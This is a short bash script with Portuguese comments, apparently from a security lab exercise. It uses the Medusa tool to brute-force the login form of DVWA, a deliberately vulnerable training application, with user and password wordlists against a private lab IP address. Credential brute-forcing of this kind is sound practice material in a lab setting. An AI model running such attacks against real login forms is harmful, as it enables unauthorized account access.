#!/bin/bash
# Cenário 2: Automação de tentativas em formulário Web (DVWA) com Medusa
# Uso: ./ataque_dvwa.sh <IP_ALVO>

TARGET=${1:-192.168.56.101}

echo "[*] Executando força bruta no formulário de login do DVWA em $TARGET..."
medusa -h "$TARGET" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -t 4 -f
